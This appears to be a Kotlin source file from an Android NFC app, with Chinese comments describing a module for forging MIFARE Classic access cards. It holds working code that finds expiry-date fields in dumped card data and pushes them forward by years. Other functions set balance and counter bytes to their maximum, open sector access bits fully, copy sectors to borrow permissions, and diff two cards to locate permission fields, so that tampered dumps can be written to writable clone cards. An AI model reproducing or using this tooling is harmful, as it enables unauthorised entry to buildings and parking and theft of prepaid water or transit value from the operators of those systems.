package com.nfcgo.app.attack

import com.nfcgo.app.nfc.Crypto1
import com.nfcgo.app.nfc.hexToBytes
import com.nfcgo.app.nfc.toHex
import com.nfcgo.app.nfc.spacedHex

import com.nfcgo.app.data.BlockData
import com.nfcgo.app.data.CardRepository
import com.nfcgo.app.data.MifareClassicDump
import com.nfcgo.app.data.NfcCard
import com.nfcgo.app.data.SectorDump
import java.text.SimpleDateFormat
import java.util.Calendar
import java.util.Date
import java.util.Locale

/**
 * 通行凭证伪造：在已转储的 M1 卡数据上做“有意义的篡改”，再写回魔法卡。
 *
 * 门禁 / 梯控 / 水控 / 停车场系统的 M1 数据区普遍存放着：
 *  - 有效期（BCD 的 YYYYMMDD、Unix 秒、或“2000 年起的天数”）；
 *  - 次数 / 余额（小端 int）；
 *  - 权限位（楼层、门组、管理标志）；
 *  - 扇区尾块的访问位（决定读卡器能否读、能否写）。
 *
 * 本模块不猜某一个厂商的私有布局，而是给出可验证的字段定位（[findFields]）+ 常见
 * 篡改操作（[apply]），由使用者根据两张同系统卡的差异确认后落盘。这是“伪造”而不是
 * 盲目全 FF 的关键：读卡器只校验它关心的那几个字节。
 */
object Forge {

    /** 扫描到的候选字段。 */
    data class Field(
        val sector: Int,
        val block: Int,
        val offset: Int,
        val kind: Kind,
        val rawHex: String,
        val readable: String,
    ) {
        enum class Kind { BcdDate, BcdDateLe, UnixSeconds, UnixSecondsLe, DaysSince2000, DaysSince2000Le }
    }

    enum class Op(val label: String) {
        FullAccess("访问位改为全开（FF078069）"),
        FillDataFF("数据块填 0xFF（权限位常见做法）"),
        FillData00("数据块清零（恢复空白卡）"),
        DatesPlusYear("有效期 +1 年"),
        DatesPlusFive("有效期 +5 年"),
        ResetCounters("计数/余额字节置 FF"),
    }

    // ------------------------------------------------------------ 字段定位

    fun findFields(dump: MifareClassicDump): List<Field> {
        val out = mutableListOf<Field>()
        for (s in dump.sectors) {
            val n = s.blocks.size
            for (b in s.blocks) {
                if (b.index == n - 1 || !b.readable || b.hex.length != 32) continue
                val bytes = b.hex.hexToBytes()
                // 同一块内的候选可能重叠（例如 BCD 日期与“天数”会抢同样几个字节），
                // 先命中的优先，并把它占用的字节锁住，避免伪造时互相覆盖。
                val used = BooleanArray(16)
                for (off in 0..12) {
                    if ((off until off + 4).any { used[it] }) continue
                    detectAt(bytes, off)?.let { (kind, text) ->
                        out += Field(s.index, b.index, off, kind, bytes.copyOfRange(off, off + 4).toHex(), text)
                        for (i in off until off + 4) used[i] = true
                    }
                }
            }
        }
        return out
    }

    private fun detectAt(b: ByteArray, off: Int): Pair<Field.Kind, String>? {
        val be = ((b[off].toInt() and 0xFF) shl 24) or ((b[off + 1].toInt() and 0xFF) shl 16) or
            ((b[off + 2].toInt() and 0xFF) shl 8) or (b[off + 3].toInt() and 0xFF)
        val le = Integer.reverseBytes(be)

        bcdDate(be)?.let { return Field.Kind.BcdDate to it }
        bcdDate(le)?.let { return Field.Kind.BcdDateLe to it }
        epoch(be)?.let { return Field.Kind.UnixSeconds to it }
        epoch(le)?.let { return Field.Kind.UnixSecondsLe to it }
        // 2 字节“2000 年起天数”：只在半字对齐、另一半为 0x0000 时判定，避免随机数据误报
        for (o in intArrayOf(off, off + 2)) {
            if (o != off || off % 2 != 0) continue
            val other = if (o == off) (off + 2) else off
            if (other + 2 > b.size) continue
            val otherZero = b[other] == 0.toByte() && b[other + 1] == 0.toByte()
            if (!otherZero) continue
            val v = ((b[o].toInt() and 0xFF) shl 8) or (b[o + 1].toInt() and 0xFF)
            if (v in 1..15000) {
                return Field.Kind.DaysSince2000 to "${fmtDate(dayToMillis(v))}（$v 天）"
            }
            val vLe = ((b[o + 1].toInt() and 0xFF) shl 8) or (b[o].toInt() and 0xFF)
            if (vLe in 1..15000) {
                return Field.Kind.DaysSince2000Le to "${fmtDate(dayToMillis(vLe))}（$vLe 天）"
            }
        }
        return null
    }

    private fun bcdDate(v: Int): String? {
        val b0 = (v ushr 24) and 0xFF
        val b1 = (v ushr 16) and 0xFF
        val b2 = (v ushr 8) and 0xFF
        val b3 = v and 0xFF
        val year = bcd(b0) * 100 + bcd(b1)
        val month = bcd(b2)
        val day = bcd(b3)
        if (year in 2000..2099 && month in 1..12 && day in 1..31) {
            return String.format(Locale.US, "%04d-%02d-%02d", year, month, day)
        }
        return null
    }

    private fun bcd(x: Int): Int {
        val hi = (x ushr 4) and 0xF
        val lo = x and 0xF
        if (hi > 9 || lo > 9) return -1
        return hi * 10 + lo
    }

    private fun epoch(v: Int): String? {
        if (v <= 946684800) return null // 2000-01-01
        if (v >= 2208988800L.toInt() && v > 0) return null
        val ms = v.toLong() * 1000
        if (ms > System.currentTimeMillis() + 20L * 365 * 86400_000) return null
        return fmtDate(ms)
    }

    private fun dayToMillis(days: Int): Long {
        val c = Calendar.getInstance()
        c.clear()
        c.set(2000, Calendar.JANUARY, 1)
        c.add(Calendar.DAY_OF_YEAR, days)
        return c.timeInMillis
    }

    private fun fmtDate(ms: Long): String =
        SimpleDateFormat("yyyy-MM-dd", Locale.US).format(Date(ms))

    // ------------------------------------------------------------ 篡改

    data class Result(val dump: MifareClassicDump, val notes: List<String>)

    fun apply(
        dump: MifareClassicDump,
        op: Op,
        sectors: Set<Int> = dump.sectors.map { it.index }.toSet(),
    ): Result {
        val notes = mutableListOf<String>()
        val sectorsOut = dump.sectors.map { s ->
            if (s.index !in sectors) return@map s
            when (op) {
                Op.FullAccess -> {
                    val trailer = s.blocks.lastOrNull()
                    if (trailer == null || !trailer.readable) {
                        notes += "扇区 ${s.index}：尾块不可读，访问位未改"
                        s
                    } else {
                        val ka = s.keyAHex ?: trailer.hex.substring(0, 12)
                        val kb = s.keyBHex ?: trailer.hex.substring(20, 32)
                        val newTrailer = (ka + "FF078069" + kb).hexToBytes()
                        notes += "扇区 ${s.index}：访问位 → FF078069（KeyA/KeyB 不变）"
                        s.copy(
                            blocks = s.blocks.map {
                                if (it.index == trailer.index) it.copy(hex = newTrailer.toHex(), readable = true) else it
                            },
                            accessBitsHex = "FF078069",
                        )
                    }
                }

                Op.FillDataFF, Op.FillData00 -> {
                    val fill = if (op == Op.FillDataFF) 0xFF else 0x00
                    val n = s.blocks.size
                    var touched = 0
                    val blocks = s.blocks.map { b ->
                        if (b.index == n - 1) b else {
                            touched++
                            b.copy(hex = ByteArray(16) { fill.toByte() }.toHex(), readable = true)
                        }
                    }
                    notes += "扇区 ${s.index}：$touched 个数据块填 0x%02X".format(fill)
                    s.copy(blocks = blocks)
                }

                Op.DatesPlusYear, Op.DatesPlusFive, Op.ResetCounters -> s // 在下面统一处理
            }
        }
        if (op in setOf(Op.DatesPlusYear, Op.DatesPlusFive)) {
            val years = if (op == Op.DatesPlusYear) 1 else 5
            val patched = shiftDates(
                MifareClassicDump(dump.type, dump.sectorCount, sectorsOut), years, sectors, notes,
            )
            return Result(patched, notes)
        }
        if (op == Op.ResetCounters) {
            val patched = resetCounters(
                MifareClassicDump(dump.type, dump.sectorCount, sectorsOut), sectors, notes,
            )
            return Result(patched, notes)
        }
        return Result(MifareClassicDump(dump.type, dump.sectorCount, sectorsOut), notes)
    }

    /** 把所有可识别日期字段整体平移。 */
    fun shiftDates(
        dump: MifareClassicDump,
        years: Int,
        sectors: Set<Int> = dump.sectors.map { it.index }.toSet(),
        notes: MutableList<String> = mutableListOf(),
    ): MifareClassicDump {
        val fields = findFields(dump).filter { it.sector in sectors }
        if (fields.isEmpty()) {
            notes += "未找到可识别的日期字段（BCD / Unix 秒 / 天数）"
            return dump
        }
        var data = dump
        fields.forEach { f ->
            data = patchField(data, f, years)
            notes += "扇区 ${f.sector} 块 ${f.block} 偏移 ${f.offset}：${f.readable} → +${years} 年"
        }
        return data
    }

    private fun patchField(dump: MifareClassicDump, f: Field, years: Int): MifareClassicDump {
        val sectors = dump.sectors.map { s ->
            if (s.index != f.sector) return@map s
            val blocks = s.blocks.map { b ->
                if (b.index != f.block || b.hex.length != 32) return@map b
                val bytes = b.hex.hexToBytes()
                val v = bytes.copyOfRange(f.offset, f.offset + 4)
                val patched = when (f.kind) {
                    Field.Kind.BcdDate -> shiftBcd(v, years)
                    Field.Kind.BcdDateLe -> shiftBcd(v.reversedArray(), years)?.reversedArray()
                    Field.Kind.UnixSeconds -> shiftEpoch(v, years)
                    Field.Kind.UnixSecondsLe -> shiftEpoch(v.reversedArray(), years)?.reversedArray()
                    Field.Kind.DaysSince2000, Field.Kind.DaysSince2000Le -> {
                        val days = years * 365
                        val u = ((v[0].toInt() and 0xFF) shl 8) or (v[1].toInt() and 0xFF)
                        val nv = (u + days).coerceIn(0, 0xFFFF)
                        byteArrayOf((nv ushr 8).toByte(), nv.toByte())
                    }
                } ?: return@map b
                patched.copyInto(bytes, f.offset)
                b.copy(hex = bytes.toHex())
            }
            s.copy(blocks = blocks)
        }
        return MifareClassicDump(dump.type, dump.sectorCount, sectors)
    }

    private fun shiftBcd(v: ByteArray, years: Int): ByteArray? {
        if (v.size < 4) return null
        val y = bcd(v[0].toInt() and 0xFF) * 100 + bcd(v[1].toInt() and 0xFF)
        val m = bcd(v[2].toInt() and 0xFF)
        val d = bcd(v[3].toInt() and 0xFF)
        if (y !in 2000..2099 || m !in 1..12 || d !in 1..31) return null
        val c = Calendar.getInstance()
        c.clear()
        c.set(y, m - 1, d)
        c.add(Calendar.YEAR, years)
        val ny = c.get(Calendar.YEAR)
        val nm = c.get(Calendar.MONTH) + 1
        val nd = c.get(Calendar.DAY_OF_MONTH)
        return byteArrayOf(
            (((ny / 1000) % 10 shl 4) or ((ny / 100) % 10)).toByte(),
            ((((ny / 10) % 10) shl 4) or (ny % 10)).toByte(),
            (((nm / 10 shl 4) or (nm % 10))).toByte(),
            (((nd / 10 shl 4) or (nd % 10))).toByte(),
        )
    }

    private fun shiftEpoch(v: ByteArray, years: Int): ByteArray? {
        val u = ((v[0].toInt() and 0xFF) shl 24) or ((v[1].toInt() and 0xFF) shl 16) or
            ((v[2].toInt() and 0xFF) shl 8) or (v[3].toInt() and 0xFF)
        if (u <= 946684800) return null
        val c = Calendar.getInstance()
        c.timeInMillis = u.toLong() * 1000
        c.add(Calendar.YEAR, years)
        val nv = (c.timeInMillis / 1000).toInt()
        return byteArrayOf(
            (nv ushr 24).toByte(), (nv ushr 16).toByte(), (nv ushr 8).toByte(), nv.toByte(),
        )
    }

    /** 计数/余额常见位置：把“看起来像次数”的 4 字节小端值置为 0xFFFFFFFF。 */
    fun resetCounters(
        dump: MifareClassicDump,
        sectors: Set<Int> = dump.sectors.map { it.index }.toSet(),
        notes: MutableList<String> = mutableListOf(),
    ): MifareClassicDump {
        var count = 0
        val out = dump.sectors.map { s ->
            if (s.index !in sectors) return@map s
            val n = s.blocks.size
            val blocks = s.blocks.map { b ->
                if (b.index == n - 1 || !b.readable || b.hex.length != 32) return@map b
                val bytes = b.hex.hexToBytes()
                var changed = false
                var off = 0
                while (off <= 12) {
                    val le = (bytes[off].toInt() and 0xFF) or ((bytes[off + 1].toInt() and 0xFF) shl 8) or
                        ((bytes[off + 2].toInt() and 0xFF) shl 16) or ((bytes[off + 3].toInt() and 0xFF) shl 24)
                    if (le in 1..200000) {
                        for (i in 0 until 4) bytes[off + i] = 0xFF.toByte()
                        changed = true
                        count++
                        off += 4
                    } else {
                        off++
                    }
                }
                if (changed) b.copy(hex = bytes.toHex()) else b
            }
            s.copy(blocks = blocks)
        }
        if (count == 0) notes += "未发现明显的计数字段" else notes += "已把 $count 处计数字节置为 FF"
        return MifareClassicDump(dump.type, dump.sectorCount, out)
    }

    /** 直接改写某个块。 */
    fun setBlock(dump: MifareClassicDump, sector: Int, block: Int, hex: String): Result {
        val bytes = runCatching { hex.hexToBytes() }.getOrNull()
        if (bytes == null || bytes.size != 16) {
            return Result(dump, listOf("块数据必须是 32 位 hex（16 字节）"))
        }
        val out = dump.sectors.map { s ->
            if (s.index != sector) s
            else s.copy(blocks = s.blocks.map { b ->
                if (b.index == block) b.copy(hex = bytes.toHex(), readable = true) else b
            })
        }
        return Result(MifareClassicDump(dump.type, dump.sectorCount, out), listOf("扇区 $sector 块 $block 已改写"))
    }

    /** 两张同系统卡的差异，用于定位“有效期/权限”字段。 */
    fun diff(a: MifareClassicDump, b: MifareClassicDump): List<String> {
        val out = mutableListOf<String>()
        for (sa in a.sectors) {
            val sb = b.sectors.firstOrNull { it.index == sa.index } ?: continue
            for (ba in sa.blocks) {
                val bb = sb.blocks.firstOrNull { it.index == ba.index } ?: continue
                if (ba.hex.length != 32 || bb.hex.length != 32) continue
                if (ba.hex == bb.hex) continue
                val x = ba.hex.hexToBytes()
                val y = bb.hex.hexToBytes()
                val diffs = (0 until 16).filter { x[it] != y[it] }
                if (diffs.isNotEmpty()) {
                    out += "扇区 ${sa.index} 块 ${ba.index}：差异字节 ${diffs.joinToString(",")} " +
                        "(${x.toHex()} → ${y.toHex()})"
                }
            }
        }
        return out
    }

    /** 生成派生卡（不覆盖原卡），用于写入或继续编辑。 */
    fun deriveCard(source: NfcCard, dump: MifareClassicDump, suffix: String): NfcCard =
        source.copy(
            id = CardRepository.newId(),
            name = "${source.name}·$suffix",
            createdAt = System.currentTimeMillis(),
            mifareClassic = dump,
            sizeBytes = dump.sectors.sumOf { it.blocks.size } * 16,
        )

    /** 把某个扇区的数据整体复制到另一个扇区（同系统借权限的常用手法）。 */
    fun copySector(dump: MifareClassicDump, from: Int, to: Int): Result {
        val src = dump.sectors.firstOrNull { it.index == from }
            ?: return Result(dump, listOf("源扇区不存在"))
        val srcData = src.blocks.filter { it.index < src.blocks.size - 1 }
        val out = dump.sectors.map { s ->
            if (s.index != to) s else s.copy(blocks = s.blocks.map { b ->
                if (b.index >= src.blocks.size - 1) b
                else b.copy(hex = srcData[b.index].hex, readable = srcData[b.index].readable)
            })
        }
        return Result(
            MifareClassicDump(dump.type, dump.sectorCount, out),
            listOf("扇区 $from 的数据块已复制到扇区 $to（尾块保持不变）"),
        )
    }

    fun emptyBlock(): BlockData = BlockData(0, "", false)

    fun describe(dump: MifareClassicDump): List<String> {
        val lines = mutableListOf<String>()
        val fields = findFields(dump)
        if (fields.isEmpty()) {
            lines += "未识别到日期字段；可先用两张同系统卡做差异对比"
        } else {
            lines += "候选日期字段 ${fields.size} 处"
            fields.take(8).forEach {
                lines += "扇区 ${it.sector} 块 ${it.block} @${it.offset}：${it.readable}（${it.kind}）"
            }
        }
        return lines
    }
}
